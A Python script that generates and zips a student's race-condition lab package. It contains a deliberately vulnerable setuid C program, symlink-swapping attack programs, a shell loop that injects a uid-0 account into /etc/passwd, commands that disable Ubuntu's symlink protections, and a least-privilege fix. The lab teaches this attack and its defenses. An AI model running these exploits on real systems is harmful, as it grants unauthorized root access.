# -*- coding: utf-8 -*-
import os
import zipfile

BASE = r"D:\forcollege\wlgfjs\lab11_work\lab11_code_2023141420127"
os.makedirs(BASE, exist_ok=True)

files = {}

files["vulp.c"] = '''#include <stdio.h>
#include <unistd.h>
#include <string.h>

int main()
{
    char *fn = "/tmp/XYZ";
    char buffer[60];
    FILE *fp;

    /* 获取用户输入 */
    scanf("%50s", buffer);

    if (!access(fn, W_OK)) {                      /* ① 以真实用户 ID 检查 */
        fp = fopen(fn, "a+");                     /* ② 以 root 有效用户 ID 打开 */
        fwrite("\\n", sizeof(char), 1, fp);
        fwrite(buffer, sizeof(char), strlen(buffer), fp);
        fclose(fp);
    }
    else printf("No permission \\n");
}
'''

files["vulp_sleep.c"] = '''#include <stdio.h>
#include <unistd.h>
#include <string.h>

/* 任务 2.A:在 access() 与 fopen() 之间加入 sleep(10),模拟慢速机器 */
int main()
{
    char *fn = "/tmp/XYZ";
    char buffer[60];
    FILE *fp;

    /* 获取用户输入 */
    scanf("%50s", buffer);

    if (!access(fn, W_OK)) {                      /* ① 以真实用户 ID 检查 */
        sleep(10);                                /* 模拟慢速机器:10 秒时间窗口 */
        fp = fopen(fn, "a+");                     /* ② 以 root 有效用户 ID 打开 */
        fwrite("\\n", sizeof(char), 1, fp);
        fwrite(buffer, sizeof(char), strlen(buffer), fp);
        fclose(fp);
    }
    else printf("No permission \\n");
}
'''

files["attack.c"] = '''#include <unistd.h>

/* 任务 2.B 基础版攻击程序:在 /dev/null 与 /etc/passwd 之间反复切换链接 */
int main()
{
    while (1) {
        unlink("/tmp/XYZ"); symlink("/dev/null",   "/tmp/XYZ");
        usleep(100);
        unlink("/tmp/XYZ"); symlink("/etc/passwd", "/tmp/XYZ");
        usleep(100);
    }
    return 0;
}
'''

files["attack2.c"] = '''#define _GNU_SOURCE
#include <stdio.h>
#include <unistd.h>

/* 任务 2.B 改进版:用 renameat2(RENAME_EXCHANGE) 原子交换两条链接 */
int main()
{
    unsigned int flags = RENAME_EXCHANGE;

    /* 两条符号链接只在开始时建立一次 */
    unlink("/tmp/XYZ"); symlink("/dev/null",   "/tmp/XYZ");
    unlink("/tmp/ABC"); symlink("/etc/passwd", "/tmp/ABC");

    /* 循环内只做原子交换:每交换一次,/tmp/XYZ 与 /tmp/ABC 的指向互换 */
    while (1) {
        renameat2(0, "/tmp/XYZ", 0, "/tmp/ABC", flags);
        usleep(100);
    }
    return 0;
}
'''

files["vulp_fixed.c"] = '''#include <stdio.h>
#include <unistd.h>
#include <string.h>

/* 防护一:应用最小权限原则,进入 main() 后立即放弃 root 权限 */
int main()
{
    char *fn = "/tmp/XYZ";
    char buffer[60];
    FILE *fp;
    uid_t euid;

    euid = geteuid();      /* 保存有效 uid(root) */
    seteuid(getuid());     /* 暂时放弃 root 权限 */

    /* 获取用户输入 */
    scanf("%50s", buffer);

    if (!access(fn, W_OK)) {
        fp = fopen(fn, "a+");
        if (fp == NULL) {                 /* 打不开 = 真实用户确实无权写该文件 */
            perror("fopen");
            return 1;
        }
        fwrite("\\n", sizeof(char), 1, fp);
        fwrite(buffer, sizeof(char), strlen(buffer), fp);
        fclose(fp);
    }
    else printf("No permission \\n");

    return 0;
}
'''

files["attack_process.sh"] = '''#!/bin/bash
CHECK_FILE="ls -l /etc/passwd"

old=$($CHECK_FILE)
new=$($CHECK_FILE)

while [ "$old" == "$new" ]      # 检查 /etc/passwd 是否被修改
do
    echo "test:U6aMy0wojraho:0:0:test:/root:/bin/bash" | ./vulp   # 运行漏洞程序
    new=$($CHECK_FILE)
done

echo "STOP... The passwd file has been changed"
'''

files["input.txt"] = '''test:U6aMy0wojraho:0:0:test:/root:/bin/bash
'''

files["README.md"] = '''# 竞态条件漏洞实验代码说明

姓名:陈思妍  学号:2023141420127

| 文件 | 对应任务 | 说明 |
| --- | --- | --- |
| vulp.c | 任务 1 / 2.B | 存在 TOCTOU 竞态条件漏洞的 setuid 程序(无 sleep) |
| vulp_sleep.c | 任务 2.A | 在 access() 与 fopen() 之间加入 sleep(10) 的模拟版本 |
| attack.c | 任务 2.B | 基础版攻击程序,在 /dev/null 与 /etc/passwd 之间反复切换符号链接 |
| attack2.c | 任务 2.B 改进 | 用 renameat2(RENAME_EXCHANGE) 原子交换 /tmp/XYZ 与 /tmp/ABC |
| vulp_fixed.c | 防护一 | 最小权限原则修复版:seteuid(getuid()) 放弃 root 并检查 fopen 返回值 |
| attack_process.sh | 任务 2.B | 循环运行 vulp 并监控 /etc/passwd 是否被修改 |
| input.txt | 任务 2 | 要写入密码文件的 test 帐户记录 |

## 使用方法

```bash
# 0. 关闭防护
sudo sysctl -w fs.protected_symlinks=0
sudo sysctl -w fs.protected_regular=0

# 1. 编译漏洞程序并设置 setuid
gcc vulp.c -o vulp
sudo chown root vulp
sudo chmod 4755 vulp

# 2. 任务 2.A:模拟慢速机器
gcc vulp_sleep.c -o vulp
sudo chown root vulp && sudo chmod 4755 vulp
ln -sf /dev/null /tmp/XYZ
echo "test:U6aMy0wojraho:0:0:test:/root:/bin/bash" | ./vulp
# 在 10 秒内另开终端执行:ln -sf /etc/passwd /tmp/XYZ

# 3. 任务 2.B:真实攻击
gcc vulp.c -o vulp
sudo chown root vulp && sudo chmod 4755 vulp
gcc attack.c -o attack
chmod +x attack_process.sh
# 终端 A:./attack
# 终端 B:./attack_process.sh

# 4. 改进版攻击
gcc attack2.c -o attack2
# 终端 A:./attack2   终端 B:./attack_process.sh

# 5. 防护一:最小权限原则
gcc vulp_fixed.c -o vulp
sudo chown root vulp && sudo chmod 4755 vulp
# 再次运行 ./attack2 与 ./attack_process.sh,观察攻击失败

# 6. 防护二:Ubuntu 内置保护
gcc vulp.c -o vulp
sudo chown root vulp && sudo chmod 4755 vulp
sudo sysctl -w fs.protected_symlinks=1
# 再次运行 ./attack2 与 ./attack_process.sh,观察 No permission 与 Segmentation fault
```
'''

for name, content in files.items():
    with open(os.path.join(BASE, name), "w", encoding="utf-8", newline="\n") as f:
        f.write(content)

zip_path = r"D:\forcollege\wlgfjs\homework\lab11_code_2023141420127.zip"
if os.path.exists(zip_path):
    os.remove(zip_path)
with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as z:
    for name in files:
        z.write(os.path.join(BASE, name), os.path.join("lab11_code_2023141420127", name))

print("zip:", zip_path, os.path.getsize(zip_path), "bytes")
for name in files:
    print(" ", name, os.path.getsize(os.path.join(BASE, name)))
